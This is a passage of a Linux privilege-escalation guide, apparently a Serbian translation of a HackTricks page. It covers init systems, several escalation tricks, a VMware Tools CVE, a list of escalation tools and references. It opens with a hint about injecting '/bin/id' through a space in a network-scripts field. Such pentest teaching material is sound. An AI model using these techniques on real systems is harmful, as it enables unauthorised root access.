ONBOOT=yes
DEVICE=eth0
```

(_Обратите пажњу на размак између Network и /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd и rc.d**

Директоријум `/etc/init.d` садржи **скрипте** за System V init (SysVinit), **класични систем за управљање услугама у Linux-у**. Он обухвата скрипте за `start`, `stop`, `restart`, а понекад и `reload` услуга. Оне се могу извршавати директно или преко симболичких веза у директоријуму `/etc/rc?.d/`. У системима Red Hat-а алтернативна путања је `/etc/rc.d/init.d`.

С друге стране, `/etc/init` је повезан са **Upstart-ом**, новијим системом за **управљање услугама** који је увео Ubuntu и који користи конфигурационе датотеке за задатке управљања услугама. Упркос преласку на Upstart, SysVinit скрипте се и даље користе упоредо са Upstart конфигурацијама захваљујући слоју компатибилности у Upstart-у.

**systemd** се појављује као савремен систем за иницијализацију и управљање услугама, са напредним могућностима као што су покретање демона на захтев, управљање аутоматским монтирањем и снимци стања система. Датотеке распоређује у `/usr/lib/systemd/` за пакете дистрибуције и у `/etc/systemd/system/` за измене администратора, чиме поједностављује администрацију система.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Други трикови

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Повећање привилегија преко NFS-а


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Излазак из ограничених љуски


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Okviri za rutovanje Androida: zloupotreba kanala upravljača

Okviri za rutovanje Androida obično presreću sistemski poziv kako bi upravljaču u korisničkom prostoru izložili privilegovane funkcije jezgra. Slaba autentifikacija upravljača (npr. provere potpisa zasnovane na redosledu FD-ova ili loše šeme lozinki) može lokalnoj aplikaciji omogućiti da se predstavi kao upravljač i dobije root privilegije na već rutovanim uređajima. Više informacija i detalji o eksploataciji:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>LPE kroz otkrivanje usluge VMware Tools (CWE-426) pomoću izvršavanja zasnovanog na regex-u (CVE-2025-41244)

Otkrivanje usluga zasnovano na regex-u u VMware Tools/Aria Operations može da izdvoji putanju do binarne datoteke iz komandnih linija procesa i izvrši je uz -v u privilegovanom kontekstu. Previše permisivni obrasci (npr. oni koji koriste \S) mogu da podudaraju napadačeve procese koji osluškuju, a postavljeni su na lokacijama sa mogućnošću upisa (npr. /tmp/httpd), što dovodi do izvršavanja kao root (CWE-426, nepouzdana putanja pretrage).<sup>[[27]](#references)</sup>

Više informacija i uopšteni obrazac primenljiv na druge sisteme za otkrivanje/nadgledanje potražite ovde:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Bezbednosne zaštite jezgra

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Додатна помоћ

[Статичке извршне датотеке Impacket-а](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Alati za eskalaciju privilegija na Linux/Unix sistemima

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Najbolji alat za pronalaženje načina za lokalnu eskalaciju privilegija na Linuxu:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(opcija -t)\
**Пребројавачи**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Provera eskalacije privilegija na Unixu:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Provera privilegija na Linuxu:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Popisuje ranjivosti jezgra u Linuxu i macOS-u [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Metasploit:** _**multi/recon/local_exploit_suggester**_\
**Predlagač Linux eksploita:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (fizički pristup):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Zbirka dodatnih skripti**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [0xdf – HTB Planning (eskalacija privilegija putem Crontab UI-ja, ponovna upotreba kredencijala za zip -P)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: falsifikovani .text_sig sadržaj za monitor koji se izvršava putem cron-a](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025: Zaobilaženje Neighborhood Watch-a (otmica sudo env_keep PATH)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Osnove eskalacije privilegija u Linuxu](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Vodič za eskalaciju privilegija u Linuxu](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Napad i odbrana: tehnike eskalacije privilegija u Linuxu iz 2016.](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Niko ne očekuje izvršavanje komandi!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (eskalacija privilegija u Linuxu)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Prolazak kroz laboratorijske vežbe - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Saveti i trikovi za eskalaciju privilegija u Linuxu](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: alat za enumeraciju i eskalaciju privilegija u Linuxu](https://github.com/rtcrowley/linux-private-i)
- [14] [Šta je soket?](https://www.linux.com/news/what-socket/)
- [15] [Peppo (Proving Grounds) – prikaz rešenja](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Priključite se na D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [SUID izvršne datoteke i eskalacija privilegija u Linuxu](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo, 2. deo – eskalacija privilegija u Linuxu](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Kako upravljati ACL-ovima u Linuxu](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [root na Redhat/CentOS sistemu putem network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [Šta je systemd?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (ubrizgavanje bash aritmetičkih izraza putem logova, kompletan lanac)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU Bash priručnik – BASH_ENV (datoteka za pokretanje u neinteraktivnom režimu)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB okruženje (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + eskalacija privilegija putem TF_VAR symlink-a)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (kopiranje pomoću pg_basebackup cron zadatka → SUID bash)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Ви то именујете, VMware га унапређује (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Ескалација привилегија помоћу Sudo Chroot-а](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – Рањивости CVE-2025-32462 и CVE-2025-32463 за ескалацију привилегија у Sudo-у](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Прегледано](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – Директоријуми за складиштење PYC датотека](https://peps.python.org/pep-3147/)
- [32] [Python документација за importlib](https://docs.python.org/3/library/importlib.html)
- [33] [проблем бр. 74 у пројекту polkit/polkit](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Објава корисника @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com – Бележење лозинки на Linux-у](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at – Појединости о стању трке у logrotate-у](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Python 3.10 документација – `site` и конфигурационе датотеке путања](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
